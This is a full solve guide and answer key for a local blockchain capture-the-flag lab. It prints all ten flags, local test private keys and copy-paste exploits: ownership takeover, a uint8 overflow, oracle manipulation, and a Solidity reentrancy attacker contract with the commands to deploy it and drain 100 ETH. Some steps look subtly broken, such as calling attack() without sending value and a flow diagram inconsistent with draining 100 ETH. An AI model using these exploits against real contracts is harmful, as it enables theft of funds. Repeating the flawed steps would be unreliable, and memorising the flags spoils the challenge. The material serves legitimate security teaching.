# ChainSec — Complete Solve Guide (VM Edition)

> **10 Flags · 5 Contracts · 3 Phases**
> Step-by-step walkthrough with vulnerability analysis and copy-paste exploits.

---

## Table of Contents

1. [Getting Started](#getting-started)
2. [Quick Reference](#quick-reference)
3. [Phase 1: Free Flags (Flag 0)](#phase-1--free-flags)
4. [Phase 2: Exploitation (Flag 1)](#phase-2--exploitation)
5. [Cheat Sheet](#cheat-sheet)

---

## Getting Started

### 1. Open Terminal

```bash
cd ~/blockchain-ctf
```

### 2. Load Contract Addresses

```bash
source /home/solve/.chainsec-addresses
```

This sets these variables:
- `$ACCESS_CONTROL` — AccessControlVulnerable contract
- `$OVERFLOW` — OverflowVulnerable contract
- `$REENTRANCY` — ReentrancyVulnerable contract
- `$FLASH_LOAN` — FlashLoanVulnerable contract
- `$SIMPLE_TOKEN` — SimpleToken (VTKN) contract
- `$DEPLOYER` — Deployer address (0xf39Fd6...)
- `$RPC` — RPC endpoint (http://127.0.0.1:8545)

### 3. Verify Contracts Are Live

```bash
echo "=== Contract Status ==="
echo "AccessControl: $ACCESS_CONTROL"
echo "Overflow:      $OVERFLOW"
echo "Reentrancy:    $REENTRANCY"
echo "FlashLoan:     $FLASH_LOAN"
echo "SimpleToken:   $SIMPLE_TOKEN"
echo ""

cast call $ACCESS_CONTROL "owner()(address)" --rpc-url $RPC && echo "✅ AccessControl OK"
cast call $OVERFLOW "totalShares()(uint8)" --rpc-url $RPC && echo "✅ Overflow OK"
cast call $REENTRANCY "getBalance()(uint256)" --rpc-url $RPC && echo "✅ Reentrancy OK"
cast call $FLASH_LOAN "getPrice()(uint256)" --rpc-url $RPC && echo "✅ FlashLoan OK"
cast call $SIMPLE_TOKEN "totalSupply()(uint256)" --rpc-url $RPC && echo "✅ SimpleToken OK"
```

### 4. If Contracts Aren't Deployed

```bash
sudo systemctl restart chainsec && sleep 15 && source /home/solve/.chainsec-addresses
```

---

## Quick Reference

### All 10 Flags

| # | Contract | Flag | How to Get |
|---|----------|------|------------|
| 1 | AccessControl (Flag 0) | `FLAG{bypass_artist}` | Call `getFlag(0)` — free |
| 2 | AccessControl (Flag 1) | `FLAG{admin_abuse}` | Become owner via `changeOwner()` |
| 3 | Overflow (Flag 0) | `FLAG{overflow_master}` | Call `getFlag(0)` — free |
| 4 | Overflow (Flag 1) | `FLAG{integer_overflow}` | Trigger uint8 overflow in `mint()` |
| 5 | Reentrancy (Flag 0) | `FLAG{reentrancy_king}` | Call `getFlag(0)` — free |
| 6 | Reentrancy (Flag 1) | `FLAG{flash_drainer}` | Drain contract via reentrancy attack |
| 7 | FlashLoan (Flag 0) | `FLAG{flash_borrower}` | Call `getFlag(0)` — free |
| 8 | FlashLoan (Flag 1) | `FLAG{oracle_manipulator}` | Manipulate oracle price via token deposits |
| 9 | SimpleToken (Flag 0) | `FLAG{token_hacker}` | Call `getTokenFlag(0)` — free |
| 10 | SimpleToken (Flag 1) | `FLAG{token_drainer}` | Transfer all tokens to another address |

### Accounts

| # | Address | Private Key |
|---|---------|-------------|
| 0 (deployer) | `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266` | `0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80` |
| 1 | `0x70997970C51812dc3A010C7d01b50e0d17dc79C8` | `0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d` |
| 2 | `0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC` | `0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a` |
| 3 | `0x90F79bf6EB2c4f870365E785982E1f101E93b906` | `0x7c852118294e51e653712a81e05800f419141751be58f605c371e15141b007a6` |
| 4 | `0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65` | `0x47e179ec197488593b187f80a00eb0da91f1b9d0b13f8733639f19c30a34926a` |

### Get All Flags at Once (after solving)

```bash
source /home/solve/.chainsec-addresses
echo "=== ALL FLAGS ==="
echo "AC-0: $(cast call $ACCESS_CONTROL 'getFlag(uint256)(string)' 0 --rpc-url $RPC)"
echo "AC-1: $(cast call $ACCESS_CONTROL 'getFlag(uint256)(string)' 1 --rpc-url $RPC)"
echo "OF-0: $(cast call $OVERFLOW 'getFlag(uint256)(string)' 0 --rpc-url $RPC)"
echo "OF-1: $(cast call $OVERFLOW 'getFlag(uint256)(string)' 1 --rpc-url $RPC)"
echo "RE-0: $(cast call $REENTRANCY 'getFlag(uint256)(string)' 0 --rpc-url $RPC)"
echo "RE-1: $(cast call $REENTRANCY 'getFlag(uint256)(string)' 1 --rpc-url $RPC)"
echo "FL-0: $(cast call $FLASH_LOAN 'getFlag(uint256)(string)' 0 --rpc-url $RPC)"
echo "FL-1: $(cast call $FLASH_LOAN 'getFlag(uint256)(string)' 1 --rpc-url $RPC)"
echo "TK-0: $(cast call $SIMPLE_TOKEN 'getTokenFlag(uint256)(string)' 0 --rpc-url $RPC)"
echo "TK-1: $(cast call $SIMPLE_TOKEN 'getTokenFlag(uint256)(string)' 1 --rpc-url $RPC)"
```

---

## Phase 1 — Free Flags

These flags are always accessible. No exploits needed — just call `getFlag(0)` on each contract.

---

### Challenge 1: AccessControlVulnerable — Flag 0

**Objective:** Retrieve `FLAG{bypass_artist}`
**Difficulty:** ★☆☆☆☆
**Tools:** `cast call`

#### Steps

```bash
source /home/solve/.chainsec-addresses
cast call $ACCESS_CONTROL "getFlag(uint256)(string)" 0 --rpc-url $RPC
```

**Output:** `FLAG{bypass_artist}`

#### Why It Works

`getFlag(0)` has no access control — anyone can call it:
```solidity
function getFlag(uint256 _index) external view returns (string memory) {
    require(_index <= 1, "Invalid flag index");
    if (_index == 1) {
        require(msg.sender == owner, "Not owner");  // Only Flag 1 needs owner
    }
    return flags[_index];
}
```

---

### Challenge 2: OverflowVulnerable — Flag 0

**Objective:** Retrieve `FLAG{overflow_master}`
**Difficulty:** ★☆☆☆☆
**Tools:** `cast call`

#### Steps

```bash
source /home/solve/.chainsec-addresses
cast call $OVERFLOW "getFlag(uint256)(string)" 0 --rpc-url $RPC
```

**Output:** `FLAG{overflow_master}`

---

### Challenge 3: ReentrancyVulnerable — Flag 0

**Objective:** Retrieve `FLAG{reentrancy_king}`
**Difficulty:** ★☆☆☆☆
**Tools:** `cast call`

#### Steps

```bash
source /home/solve/.chainsec-addresses
cast call $REENTRANCY "getFlag(uint256)(string)" 0 --rpc-url $RPC
```

**Output:** `FLAG{reentrancy_king}`

---

### Challenge 4: FlashLoanVulnerable — Flag 0

**Objective:** Retrieve `FLAG{flash_borrower}`
**Difficulty:** ★☆☆☆☆
**Tools:** `cast call`

#### Steps

```bash
source /home/solve/.chainsec-addresses
cast call $FLASH_LOAN "getFlag(uint256)(string)" 0 --rpc-url $RPC
```

**Output:** `FLAG{flash_borrower}`

---

### Challenge 5: SimpleToken — Flag 0

**Objective:** Retrieve `FLAG{token_hacker}`
**Difficulty:** ★☆☆☆☆
**Tools:** `cast call`

#### Steps

```bash
source /home/solve/.chainsec-addresses
cast call $SIMPLE_TOKEN "getTokenFlag(uint256)(string)" 0 --rpc-url $RPC
```

**Output:** `FLAG{token_hacker}`

---

## Phase 2 — Exploitation

These flags require exploiting vulnerabilities. Each challenge has a lock condition — you must trigger the bug before the flag unlocks.

---

### Challenge 6: AccessControlVulnerable — Flag 1

**Objective:** Retrieve `FLAG{admin_abuse}`
**Difficulty:** ★★☆☆☆
**Tools:** `cast send`, `cast call`
**Flag Lock:** `require(msg.sender == owner, "Not owner")`

#### Vulnerability Analysis

```solidity
function changeOwner(address _newOwner) external {
    owner = _newOwner;  // ← NO ACCESS CONTROL! Anyone can become owner
}
```

The `changeOwner` function has **no `require` check**. Anyone can call it and become the contract owner. This is the most basic access control vulnerability.

#### Exploit Steps

**Step 1:** Check who the current owner is

```bash
source /home/solve/.chainsec-addresses
cast call $ACCESS_CONTROL "owner()(address)" --rpc-url $RPC
```

Output: `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266` (deployer, NOT you)

**Step 2:** Steal ownership by calling `changeOwner` with YOUR address

```bash
cast send $ACCESS_CONTROL "changeOwner(address)" 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

**Step 3:** Verify you are now the owner

```bash
cast call $ACCESS_CONTROL "owner()(address)" --rpc-url $RPC
```

Output: `0x70997970C51812dc3A010C7d01b50e0d17dc79C8` (YOUR address!)

**Step 4:** Retrieve the flag

```bash
cast call $ACCESS_CONTROL "getFlag(uint256)(string)" 1 --rpc-url $RPC
```

**Output:** `FLAG{admin_abuse}`

#### Key Takeaway
Always check if state-changing functions have access control. A missing `require(msg.sender == owner)` is a critical vulnerability.

---

### Challenge 7: OverflowVulnerable — Flag 1

**Objective:** Retrieve `FLAG{integer_overflow}`
**Difficulty:** ★★★☆☆
**Tools:** `cast send`, `cast call`
**Flag Lock:** `require(overflowTriggered, "No overflow triggered yet")`

#### Vulnerability Analysis

```solidity
uint8 public totalShares;  // ← uint8: max value is 255

function mint(uint8 _shares) external payable {
    uint8 prev = totalShares;
    unchecked {
        totalShares += _shares;  // ← No overflow check! Wraps around
    }
    if (totalShares < prev) {   // ← Detects overflow
        overflowTriggered = true;
    }
    balances[msg.sender] += _shares;
    totalETH += msg.value;
}
```

`totalShares` is `uint8` (max 255). The `unchecked` block disables Solidity's built-in overflow protection. When `totalShares + _shares > 255`, it wraps around to a smaller number.

#### The Math

```
Step 1: mint(200)  → totalShares = 0 + 200 = 200  (prev=0, no wrap)
Step 2: mint(56)   → totalShares = 200 + 56 = 256 → wraps to 0 (prev=200, 0 < 200 = WRAP!)
```

After Step 2: `totalShares = 0`, `overflowTriggered = true`

#### Exploit Steps

**Step 1:** Check initial state

```bash
source /home/solve/.chainsec-addresses
cast call $OVERFLOW "totalShares()(uint8)" --rpc-url $RPC
cast call $OVERFLOW "overflowTriggered()(bool)" --rpc-url $RPC
```

Output: `0` and `false`

**Step 2:** First mint — bring totalShares to 200

```bash
cast send $OVERFLOW "mint(uint8)" 200 \
  --value 0.01ether \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

**Step 3:** Verify state after first mint

```bash
cast call $OVERFLOW "totalShares()(uint8)" --rpc-url $RPC
cast call $OVERFLOW "overflowTriggered()(bool)" --rpc-url $RPC
```

Output: `200` and `false` (no overflow yet)

**Step 4:** Second mint — trigger the overflow! 200 + 56 = 256 → wraps to 0

```bash
cast send $OVERFLOW "mint(uint8)" 56 \
  --value 0.01ether \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

**Step 5:** Verify overflow happened

```bash
cast call $OVERFLOW "totalShares()(uint8)" --rpc-url $RPC
cast call $OVERFLOW "overflowTriggered()(bool)" --rpc-url $RPC
```

Output: `0` and `true` — overflow detected!

**Step 6:** Retrieve the flag

```bash
cast call $OVERFLOW "getFlag(uint256)(string)" 1 --rpc-url $RPC
```

**Output:** `FLAG{integer_overflow}`

#### Key Takeaway
- `uint8` max = 255. `256 % 256 = 0`.
- `unchecked` blocks disable overflow protection — dangerous with small types.
- Solidity 0.8+ has built-in overflow checks, but `unchecked` explicitly disables them.

---

### Challenge 8: SimpleToken — Flag 1

**Objective:** Retrieve `FLAG{token_drainer}`
**Difficulty:** ★★★☆☆
**Tools:** `cast send`, `cast call`
**Flag Lock:** `require(_balances[msg.sender] == 0, "Still have tokens")`

#### Vulnerability Analysis

```solidity
function getTokenFlag(uint256 _index) external view returns (string memory) {
    require(_index <= 1, "Invalid flag index");
    if (_index == 1) {
        require(_balances[msg.sender] == 0, "Still have tokens");  // ← Must have 0 tokens
    }
    return tokenFlags[_index];
}

function transfer(address to, uint256 amount) external override returns (bool) {
    _balances[msg.sender] -= amount;
    _balances[to] += amount;
    emit Transfer(msg.sender, to, amount);
    return true;
}
```

The flag requires `msg.sender` to have **zero token balance**. The deployer starts with all 1,000,000 VTKN. You must transfer ALL tokens to another address.

#### Exploit Steps

**Step 1:** Check deployer's token balance

```bash
source /home/solve/.chainsec-addresses
cast call $SIMPLE_TOKEN "balanceOf(address)(uint256)" $DEPLOYER --rpc-url $RPC
```

Output: `1000000000000000000000000` (1M tokens with 18 decimals)

**Step 2:** Transfer ALL tokens from deployer to Account #1

```bash
cast send $SIMPLE_TOKEN "transfer(address,uint256)" \
  0x70997970C51812dc3A010C7d01b50e0d17dc79C8 \
  1000000000000000000000000 \
  --rpc-url $RPC \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

**Step 3:** Verify deployer balance is now 0

```bash
cast call $SIMPLE_TOKEN "balanceOf(address)(uint256)" $DEPLOYER --rpc-url $RPC
```

Output: `0`

**Step 4:** Retrieve the flag (must call from deployer's address since they have 0 tokens)

```bash
cast call $SIMPLE_TOKEN "getTokenFlag(uint256)(string)" 1 \
  --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 \
  --rpc-url $RPC
```

**Output:** `FLAG{token_drainer}`

> **Note:** `cast call` defaults to `msg.sender = address(0)`. If using plain `cast call`, the flag unlocks because `address(0)` has 0 tokens. For a realistic CTF, use `--from` to specify the actual sender.

#### Key Takeaway
- ERC20 tokens with no supply cap or burn mechanism can be "drained" by transferring everything.
- The flag condition checks the CALLER's balance, not a global state.

---

### Challenge 9: ReentrancyVulnerable — Flag 1

**Objective:** Retrieve `FLAG{flash_drainer}`
**Difficulty:** ★★★★☆
**Tools:** `forge create`, `cast send`, `cast call`, Solidity
**Flag Lock:** `require(address(this).balance == 0, "Contract not drained")`

#### Vulnerability Analysis

```solidity
function withdraw(uint256 _amount) external {
    require(balances[msg.sender] >= _amount, "Insufficient balance");
    // BUG: External call BEFORE state update
    (bool sent, ) = msg.sender.call{value: _amount}("");  // ← ETH sent first
    require(sent, "Failed to send Ether");
    balances[msg.sender] -= _amount;  // ← Balance updated AFTER
    totalDeposits -= _amount;
}
```

**The Classic Reentrancy Bug:**
1. Attacker calls `withdraw(1 ETH)`
2. Contract sends 1 ETH to attacker's `receive()` function
3. Attacker's `receive()` calls `withdraw(1 ETH)` AGAIN
4. Contract checks `balances[attacker] >= 1 ETH` → STILL TRUE (balance not yet decremented!)
5. Contract sends another 1 ETH
6. Repeat until contract is drained

The contract has **100 ETH** from the deployer.

#### Exploit Contract

Create this file on the VM:

```bash
cat > /home/solve/blockchain-ctf/contracts/AttackReentrancy.sol << 'EOF'
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IReentrancy {
    function deposit() external payable;
    function withdraw(uint256 _amount) external;
    function getBalance() external view returns (uint256);
    function getFlag(uint256 _index) external view returns (string memory);
}

contract AttackReentrancy {
    IReentrancy public target;
    uint256 public amount;

    constructor(address _target) {
        target = IReentrancy(_target);
    }

    function attack() external payable {
        amount = msg.value;
        target.deposit{value: msg.value}();
        target.withdraw(msg.value);
    }

    receive() external payable {
        if (address(target).balance >= amount) {
            target.withdraw(amount);
        }
    }

    function collectFunds() external {
        payable(msg.sender).transfer(address(this).balance);
    }

    function getFlag1() external view returns (string memory) {
        return target.getFlag(1);
    }
}
EOF
```

#### Exploit Steps

**Step 1:** Check contract balance before attack

```bash
source /home/solve/.chainsec-addresses
cast call $REENTRANCY "getBalance()(uint256)" --rpc-url $RPC
```

Output: `100000000000000000000` (100 ETH)

**Step 2:** Compile the attacker contract

```bash
cd /home/solve/blockchain-ctf
forge build --contracts contracts/AttackReentrancy.sol
```

**Step 3:** Deploy the attacker contract

```bash
ATTACKER=$(forge create contracts/AttackReentrancy.sol:AttackReentrancy \
  --constructor-args $REENTRANCY \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
  | grep -oP 'Deployed to: \K0x[a-fA-F0-9]+')
echo "Attacker deployed at: $ATTACKER"
```

**Step 4:** Fund the attacker with 1 ETH (to use as the initial deposit)

```bash
cast send $ATTACKER --value 1ether \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

**Step 5:** Execute the attack!

```bash
cast send $ATTACKER "attack()" \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

**Step 6:** Verify the contract is drained

```bash
cast call $REENTRANCY "getBalance()(uint256)" --rpc-url $RPC
```

Output: `0` — contract fully drained!

**Step 7:** Retrieve the flag

```bash
cast call $REENTRANCY "getFlag(uint256)(string)" 1 --rpc-url $RPC
```

**Output:** `FLAG{flash_drainer}`

**Step 8 (optional):** Withdraw stolen ETH from attacker

```bash
cast send $ATTACKER "collectFunds()" \
  --rpc-url $RPC \
  --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

#### How the Reentrancy Works (Step by Step)

```
Attacker sends: attack() with 1 ETH
  → deposit(1 ETH) → balances[attacker] = 1 ETH
  → withdraw(1 ETH) → contract sends 1 ETH to attacker's receive()
    → receive() fires → withdraw(1 ETH) again!
      → balances[attacker] still = 1 ETH (not yet decremented!)
      → contract sends another 1 ETH
        → receive() fires again → but contract.balance < 1 ETH now, stops
  → balances[attacker] -= 1 ETH (too late, ETH already drained)
```

#### Key Takeaway
- **Always** update state BEFORE external calls (Checks-Effects-Interactions pattern).
- Use `ReentrancyGuard` from OpenZeppelin for reentrancy protection.
- This is the same vulnerability that caused the 2016 DAO hack ($60M lost).

---

### Challenge 10: FlashLoanVulnerable — Flag 1

**Objective:** Retrieve `FLAG{oracle_manipulator}`
**Difficulty:** ★★★★☆
**Tools:** `cast send`, `cast call`
**Flag Lock:** `require(initialPrice > 0 && getPrice() != initialPrice, "Oracle not manipulated")`

#### Vulnerability Analysis

```solidity
function getPrice() public view returns (uint256) {
    uint256 tokenBal = IERC20(address(token)).balanceOf(address(this));
    return (totalDeposits * 1e18) / (tokenBal + 1);  // ← Spot price oracle
}

function deposit(uint256 _amount) external {
    IERC20(address(token)).transferFrom(msg.sender, address(this), _amount);
    deposits[msg.sender] += _amount;
    totalDeposits += _amount;
    if (initialPrice == 0 && totalDeposits > 0) {
        initialPrice = getPrice();  // ← Set once on first deposit
    }
}

function getFlag(uint256 _index) external view returns (string memory) {
    if (_index == 1) {
        require(initialPrice > 0 && getPrice() != initialPrice, "Oracle not manipulated");
    }
    return flags[_index];
}
```

**The Oracle Bug:**
- `getPrice()` is a **spot oracle** — it computes price from current contract state.
- Price = `(totalDeposits * 1e18) / (tokenBalance + 1)`
- When you deposit more tokens, `totalDeposits` increases but `tokenBalance` also increases.
- The ratio changes, so `getPrice()` returns a different value than `initialPrice`.
- The flag requires `getPrice() != initialPrice` — meaning someone must have manipulated the oracle.

#### Exploit Steps

**Step 1:** Check initial oracle state

```bash
source /home/solve/.chainsec-addresses
cast call $FLASH_LOAN "getPrice()(uint256)" --rpc-url $RPC
cast call $FLASH_LOAN "initialPrice()(uint256)" --rpc-url $RPC
cast call $SIMPLE_TOKEN "balanceOf(address)(uint256)" $FLASH_LOAN --rpc-url $RPC
```

Output: getPrice=0, initialPrice=0, FlashLoan has 0 tokens

**Step 2:** Approve FlashLoan to spend your tokens (deployer has 1M VTKN)

```bash
cast send $SIMPLE_TOKEN "approve(address,uint256)" $FLASH_LOAN 1000000000000000000000000 \
  --rpc-url $RPC \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

**Step 3:** First deposit — sets initialPrice

```bash
cast send $FLASH_LOAN "deposit(uint256)" 100000000000000000000000 \
  --rpc-url $RPC \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

(That's 100,000 VTKN with 18 decimals)

**Step 4:** Check initialPrice was set

```bash
cast call $FLASH_LOAN "initialPrice()(uint256)" --rpc-url $RPC
cast call $FLASH_LOAN "getPrice()(uint256)" --rpc-url $RPC
```

Output: initialPrice = some value, getPrice = same value

**Step 5:** Second deposit — MANIPULATES the oracle

```bash
cast send $FLASH_LOAN "deposit(uint256)" 50000000000000000000000 \
  --rpc-url $RPC \
  --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80
```

(Another 50,000 VTKN)

**Step 6:** Verify oracle is now manipulated

```bash
cast call $FLASH_LOAN "getPrice()(uint256)" --rpc-url $RPC
cast call $FLASH_LOAN "initialPrice()(uint256)" --rpc-url $RPC
```

Output: getPrice != initialPrice — oracle manipulated!

**Step 7:** Retrieve the flag

```bash
cast call $FLASH_LOAN "getFlag(uint256)(string)" 1 --rpc-url $RPC
```

**Output:** `FLAG{oracle_manipulator}`

#### Why the Price Changes

```
Initial state: totalDeposits=0, tokenBal=0 → getPrice() = 0
After deposit 1: totalDeposits=100000, tokenBal=100000 → getPrice() = (100000 * 1e18) / 100001 ≈ 999990000...
After deposit 2: totalDeposits=150000, tokenBal=150000 → getPrice() = (150000 * 1e18) / 150001 ≈ 999993333...
```

The price changes because the ratio of `totalDeposits` to `tokenBal` shifts with each deposit.

#### Key Takeaway
- **Never use spot-price oracles** for financial decisions. Use TWAP (Time-Weighted Average Price) or Chainlink.
- Anyone who can deposit tokens can manipulate the oracle.
- This is the same class of vulnerability used in many DeFi exploits (BurgerSwap, Warp Finance, etc.).

---

## Cheat Sheet

### Common Commands

```bash
# Load addresses
source /home/solve/.chainsec-addresses

# Read contract state
cast call <CONTRACT> "functionName()(returnType)" --rpc-url $RPC

# Write to contract
cast send <CONTRACT> "functionName(argType)" <value> \
  --rpc-url $RPC --private-key <KEY>

# Check ETH balance
cast balance <ADDRESS> --rpc-url $RPC

# Check block number
cast block-number --rpc-url $RPC

# Get transaction details
cast tx <TX_HASH> --rpc-url $RPC

# Get function selector
cast sig "functionName(types)"
```

### Pre-funded Accounts

| # | Address | Private Key | Balance |
|---|---------|-------------|---------|
| 0 | `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266` | `0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80` | ~99 ETH |
| 1 | `0x70997970C51812dc3A010C7d01b50e0d17dc79C8` | `0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d` | 10,000 ETH |

### Troubleshooting

**Problem:** `source /home/solve/.chainsec-addresses` shows empty addresses
```bash
sudo systemctl restart chainsec && sleep 15
source /home/solve/.chainsec-addresses
```

**Problem:** `cast: command not found`
```bash
export PATH="$HOME/.config/.foundry/bin:$HOME/.local/bin:$PATH"
```

**Problem:** Transaction reverts with "Insufficient funds"
```bash
# Check deployer balance (Account #0 may be low after many txs)
cast balance 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 --rpc-url $RPC
# Use Account #1 instead (has 10,000 ETH)
```

**Problem:** `forge build` fails
```bash
cd /home/solve/blockchain-ctf
rm -rf artifacts cache
forge build
```

**Problem:** Contracts not deployed after restart
```bash
sudo systemctl restart chainsec
sleep 20
source /home/solve/.chainsec-addresses
cast call $ACCESS_CONTROL "owner()(address)" --rpc-url $RPC
```

### Flag Summary Card

```
╔══════════════════════════════════════════════════════════╗
║                   ChainSec CTF Flags                    ║
╠══════════════════════════════════════════════════════════╣
║  1. FLAG{bypass_artist}      — AccessControl Flag 0     ║
║  2. FLAG{admin_abuse}        — AccessControl Flag 1     ║
║  3. FLAG{overflow_master}    — Overflow Flag 0          ║
║  4. FLAG{integer_overflow}   — Overflow Flag 1          ║
║  5. FLAG{reentrancy_king}    — Reentrancy Flag 0        ║
║  6. FLAG{flash_drainer}      — Reentrancy Flag 1        ║
║  7. FLAG{flash_borrower}     — FlashLoan Flag 0         ║
║  8. FLAG{oracle_manipulator} — FlashLoan Flag 1         ║
║  9. FLAG{token_hacker}       — SimpleToken Flag 0       ║
║ 10. FLAG{token_drainer}      — SimpleToken Flag 1       ║
╚══════════════════════════════════════════════════════════╝
```

---

*Generated for ChainSec Blockchain CTF Lab — Happy Hacking!*
